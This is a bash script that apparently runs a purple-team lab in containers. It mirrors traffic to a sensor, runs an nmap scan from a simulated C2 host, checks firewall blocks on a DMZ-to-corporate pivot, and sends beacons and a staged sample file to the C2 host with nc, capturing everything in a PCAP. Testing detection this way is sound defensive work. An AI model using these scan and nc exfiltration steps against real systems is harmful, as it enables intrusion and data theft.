#!/usr/bin/env bash
set -uo pipefail

C2="clab-attack-sim-p1-ext-c2"
EDGE="clab-attack-sim-p1-edge-router"
DMZ="clab-attack-sim-p1-dmz-app"
CORP="clab-attack-sim-p1-corp-internal"
SENSOR="clab-attack-sim-p1-net-sensor"
PCAP_LOCAL="./sim-p1-purple.pcap"

block_pivot() {
  sudo docker exec "$EDGE" sh -c '
    if iptables-legacy -L FORWARD >/dev/null 2>&1; then
      iptables-legacy -C FORWARD -s 10.20.2.10 -d 10.20.3.10 -j DROP 2>/dev/null || \
        iptables-legacy -I FORWARD -s 10.20.2.10 -d 10.20.3.10 -j DROP
    elif iptables-nft -L FORWARD >/dev/null 2>&1; then
      iptables-nft -C FORWARD -s 10.20.2.10 -d 10.20.3.10 -j DROP 2>/dev/null || \
        iptables-nft -I FORWARD -s 10.20.2.10 -d 10.20.3.10 -j DROP
    else
      ip route replace blackhole 10.20.3.10/32
    fi
  '
}

allow_pivot() {
  sudo docker exec "$EDGE" sh -c '
    iptables-legacy -D FORWARD -s 10.20.2.10 -d 10.20.3.10 -j DROP 2>/dev/null || true
    iptables-nft -D FORWARD -s 10.20.2.10 -d 10.20.3.10 -j DROP 2>/dev/null || true
    ip route del blackhole 10.20.3.10/32 2>/dev/null || true
  '
}

block_c2() {
  sudo docker exec "$EDGE" sh -c '
    if iptables-legacy -L FORWARD >/dev/null 2>&1; then
      iptables-legacy -C FORWARD -s 10.20.2.10 -d 10.20.1.10 -j DROP 2>/dev/null || \
        iptables-legacy -I FORWARD -s 10.20.2.10 -d 10.20.1.10 -j DROP
    elif iptables-nft -L FORWARD >/dev/null 2>&1; then
      iptables-nft -C FORWARD -s 10.20.2.10 -d 10.20.1.10 -j DROP 2>/dev/null || \
        iptables-nft -I FORWARD -s 10.20.2.10 -d 10.20.1.10 -j DROP
    else
      ip route replace blackhole 10.20.1.10/32
    fi
  '
}

echo "[*] 0. Ensuring iptables is available on edge-router..."
sudo docker exec "$EDGE" sh -c '
  command -v iptables >/dev/null 2>&1 || (command -v apk >/dev/null 2>&1 && apk add --no-cache iptables >/dev/null 2>&1)
' || true

echo "[*] 1. Mirroring edge-router (eth1..eth3 -> eth4) to net-sensor..."
for iface in eth1 eth2 eth3; do
  sudo docker exec "$EDGE" tc qdisc add dev "$iface" handle ffff: ingress 2>/dev/null || true
  sudo docker exec "$EDGE" tc filter add dev "$iface" parent ffff: protocol all u32 match u32 0 0 action mirred egress mirror dev eth4 2>/dev/null || true
done

echo "[*] 2. Starting tcpdump on net-sensor (eth1)..."
sudo docker exec "$SENSOR" sh -c '
  command -v tcpdump >/dev/null 2>&1 || apk add --no-cache tcpdump >/dev/null 2>&1
  pkill -9 tcpdump 2>/dev/null || true
  rm -f /tmp/purple.pcap
'
sudo docker exec -d "$SENSOR" tcpdump -i eth1 -U -w /tmp/purple.pcap
sleep 1

if ! sudo docker exec "$SENSOR" pgrep -x tcpdump >/dev/null 2>&1; then
  echo "[!] tcpdump failed to start on $SENSOR. Exiting."
  exit 1
fi

echo ""
echo "=== [Stage 1 - TA0043 Reconnaissance] Multi-port scan ext-c2 -> dmz-app ==="
sudo docker exec "$C2" nmap -Pn -p 2222,8080,8443,9000 10.20.2.10 || true

echo ""
echo "=== [Stage 2 - Firewall Policy Check #1] Pivot DMZ -> Corp Internal BLOCKED ==="
block_pivot
if sudo docker exec "$DMZ" curl -s -I --connect-timeout 2 http://10.20.3.10:9000 >/dev/null 2>&1; then
  echo "[!] Unexpected: pivot succeeded while DROP/blackhole rule was active"
else
  echo "[BLOCKED] Lateral pivot DMZ (10.20.2.10) -> Corp Internal (10.20.3.10:9000) failed as expected."
fi

echo ""
echo "=== [Stage 3 - TA0008 / TA0011 / TA0010] Permissive window: Pivot + C2 Beacon + Small Exfil ==="
allow_pivot
sudo docker exec "$DMZ" curl -s -I --connect-timeout 2 http://10.20.3.10:9000 | head -n 1 || true

sudo docker exec "$DMZ" sh -c '
  echo "EXFIL_SAMPLE_2026_LAB_PAYLOAD" > /tmp/staging_sample.txt
  for i in 1 2 3; do
    printf "BEACON_%s_FROM_DMZ\n" "$i" | nc -w 2 10.20.1.10 4444 >/dev/null 2>&1 || true
    sleep 1
  done
  cat /tmp/staging_sample.txt | nc -w 2 10.20.1.10 4444 >/dev/null 2>&1 || true
'
echo "[EXFIL/C2] Sent 3 C2 beacons + staging_sample.txt to ext-c2 (10.20.1.10:4444)."

echo ""
echo "=== [Stage 4 - Firewall Policy Check #2] Re-enforcing block on Pivot & C2 ==="
block_pivot
block_c2

if sudo docker exec "$DMZ" curl -s -I --connect-timeout 2 http://10.20.3.10:9000 >/dev/null 2>&1; then
  echo "[!] Unexpected: pivot still open"
else
  echo "[MITIGATED] Lateral pivot DMZ -> Corp Internal is now blocked again."
fi

echo ""
echo "[*] 3. Stopping tcpdump cleanly and copying PCAP to host..."
sleep 1
sudo docker exec "$SENSOR" sh -c 'kill -INT $(pidof tcpdump) 2>/dev/null || true'
sleep 1

sudo docker cp "$SENSOR:/tmp/purple.pcap" "$PCAP_LOCAL"
ls -lh "$PCAP_LOCAL"
tcpdump -nn -r "$PCAP_LOCAL" 2>/dev/null | head -n 25 || true